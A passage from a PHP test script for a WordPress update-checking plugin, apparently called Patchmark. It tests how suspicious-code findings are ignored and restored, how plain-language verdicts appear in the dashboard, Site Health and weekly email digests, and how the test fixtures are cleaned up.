$t( 'it is only set aside for that plugin', 'danger' === current( wp_list_filter( $other['findings'], array( 'id' => 'code-embedded' ) ) )['severity'] && empty( current( wp_list_filter( $other['findings'], array( 'id' => 'code-dynamic' ) ) )['ignored'] ) );
$get( 'POST', 'ignore', array( 'plugin' => $slug, 'id' => 'code-eval', 'ignored' => false ) );
wp_clear_scheduled_hook( $Pre::HOOK );
$t( 'flagging it again restores it', array() === $Ignore::all() && 'danger' === current( wp_list_filter( Report::build( array( 'old' => WP_PLUGIN_DIR . "/$slug", 'new' => "$root/z11/$slug", 'folder' => $slug ) )['findings'], array( 'id' => 'code-eval' ) ) )['severity'] );


// Plain words: verdicts, advice, and the places a site owner looks.
$Advice = 'ClearanceClarence\Patchmark\Advice';
$Status = 'ClearanceClarence\Patchmark\Status';
$Digest = 'ClearanceClarence\Patchmark\Digest';
$Pre::run();
$t( 'three verdicts', 'ask' === $Advice::level( 1, 3 ) && 'look' === $Advice::level( 0, 2 ) && 'ok' === $Advice::level( 0, 0 ) && false !== strpos( $Advice::sentence( 2, 0 ), 'Ask a developer before updating: 2 serious findings.' ) && false !== strpos( $Advice::sentence( 0, 0 ), 'Looks like a normal update' ) );
$set  = Report::build( array( 'old' => WP_PLUGIN_DIR . "/$slug", 'new' => "$root/z11/$slug", 'folder' => $slug ) );
$eval = current( wp_list_filter( $set['findings'], array( 'id' => 'code-eval' ) ) );
$t( 'findings say what to do, in plain words', '' !== $eval['advice'] && false !== strpos( $eval['advice'], 'developer' ) && '' !== $Advice::of( 'surface-cron' ) && '' === $Advice::of( 'text-domain' ), $eval );
$flag = $Pre::flags()[ $pfile ] ?? array();
$t( 'the flag leads with the verdict', 0 === strpos( $Pre::sentence( $flag ), 'Patchmark: Ask a developer before updating' ), $Pre::sentence( $flag ) );

ob_start();
$Status::render_widget();
$html = ob_get_clean();
$t( 'the dashboard widget lists the update that is worth reading first', false !== strpos( $html, '1 plugin update is waiting' ) && false !== strpos( $html, 'Log Shop 1.1.0' ) && false !== strpos( $html, 'review=update' ), $html );
$health = $Status::test();
$t( 'Site Health reports a waiting update with serious findings', 'critical' === $health['status'] && false !== strpos( $health['description'], 'Log Shop 1.1.0' ), $health );
$Pre::set_enabled( false );
$t( 'Site Health says when the check is turned off', 'recommended' === $Status::test()['status'] && false !== strpos( $Status::test()['actions'], 'view=settings' ) );
$Pre::set_enabled( true );

$Status::activated();
ob_start();
$Status::welcome();
$first = ob_get_clean();
ob_start();
$Status::welcome();
$t( 'the welcome is shown once after activation', false !== strpos( $first, 'review=demo' ) && false !== strpos( $first, 'Check my plugins now' ) && '' === ob_get_clean(), $first );

ob_start();
ClearanceClarence\Patchmark\Updates::rows();
ClearanceClarence\Patchmark\Updates::link( array(), (object) array( 'plugin' => 'other/other.php', 'package' => 'https://downloads.wordpress.org/plugin/other.2.0.zip' ) );
$html = ob_get_clean();
$t( 'an update that is not checked yet says so', false !== strpos( $html, 'is checking this update' ), $html );

// One summary a week in place of one email per update.
$t( 'REST sets the email to weekly, and schedules it', 'weekly' === $get( 'POST', 'settings', array( 'notify' => 'weekly' ) )->get_data()['mode'] && false === $Log::notify() && false !== wp_next_scheduled( $Digest::HOOK ) );
$mails = array();
$Log::clear();
$Pre::reset();
$Pre::run();
$offer( $z11, '1.1.0' );
$keep = $now;
$now  = null;
$run();
$now = $keep;
$t( 'weekly: no email per update, before or after installing', array() === $mails && 1 === $Log::query()['total'] && 1 === count( $Log::since( time() - 60 ) ), $mails );
$put( WP_PLUGIN_DIR . "/$slug", array( "$slug.php" => $plug( '1.0.0' ), 'readme.txt' => $readme( '1.0.0' ) ) );
wp_clean_plugins_cache( false );
$sent = $Digest::send();
$t( 'weekly: one summary with what was installed and what is waiting', true === $sent && 1 === count( $mails ) && false !== strpos( $mails[0]['subject'], 'this week' ) && false !== strpos( $mails[0]['message'], 'Log Shop 1.0.0 > 1.1.0: Ask a developer before updating' ) && false !== strpos( $mails[0]['message'], 'Waiting to be installed' ) && false !== strpos( $mails[0]['message'], 'view=history' ), $mails );
$Log::clear();
$now   = new stdClass();
$mails = array();
$t( 'weekly: nothing is sent in a week without news', false === $Digest::send() && array() === $mails );
$now = $keep;
$t( 'REST sets the email back, and unschedules the summary', 'each' === $get( 'POST', 'settings', array( 'notify' => 'each' ) )->get_data()['mode'] && true === $Log::notify() && false === wp_next_scheduled( $Digest::HOOK ) && 400 === $get( 'POST', 'settings', array( 'notify' => 'hourly' ) )->get_status() );
$mails = array();
$Pre::reset();
$Pre::run();
$mails = array();

// A newer offer, a clean one, and none.
$Pre::run();
$now  = $only( "https://downloads.wordpress.org/plugin/$slug.1.2.0.zip", '1.2.0' );
$t( 'a result for another version than the one offered is not shown', array() === $Pre::flags() );
$Pre::run();
$flag = $Pre::flags()[ $pfile ] ?? array();
$t( 'a clean update is flagged as checked', 'clean' === ( $flag['state'] ?? '' ) && false !== strpos( $Pre::sentence( $flag ), 'nothing unusual' ), $flag );
ob_start();
ClearanceClarence\Patchmark\Updates::notice();
$t( 'no notice when nothing needs a look', '' === ob_get_clean() );
$t( 'REST turns the background check off', false === $get( 'POST', 'settings', array( 'precheck' => false ) )->get_data()['precheck'] && true === $Log::notify() );
$Pre::reset();
$Pre::schedule( $now );
$t( 'turned off, nothing is scheduled or checked', false === wp_next_scheduled( $Pre::HOOK ) && 0 === $Pre::run() && array() === $Pre::flags() );
$get( 'POST', 'settings', array( 'precheck' => true ) );
$Pre::run();
$now = new stdClass();
$Pre::run();
$t( 'results are removed when the update is no longer on offer', array() === $Pre::all() );
$now = null;
remove_all_filters( 'pre_site_transient_update_plugins' );
wp_set_current_user( 0 );

// Remove the test plugin, theme and update offers.
$fs = new WP_Filesystem_Direct( null );
$fs->rmdir( WP_PLUGIN_DIR . "/$slug", true );
$fs->rmdir( WP_PLUGIN_DIR . "/$fresh_slug", true );
$fs->rmdir( get_theme_root() . "/$tslug", true );
$u = get_site_transient( 'update_plugins' );
unset( $u->response[ $pfile ] );
set_site_transient( 'update_plugins', $u );
unset( $tu->response[ $tslug ] );
set_site_transient( 'update_themes', $tu );
remove_all_filters( 'pre_wp_mail' );

// Clean up.
require_once ABSPATH . 'wp-admin/includes/class-wp-filesystem-base.php';
require_once ABSPATH . 'wp-admin/includes/class-wp-filesystem-direct.php';
( new WP_Filesystem_Direct( null ) )->rmdir( $root, true );

echo "\n$pass passed, $fail failed\n";
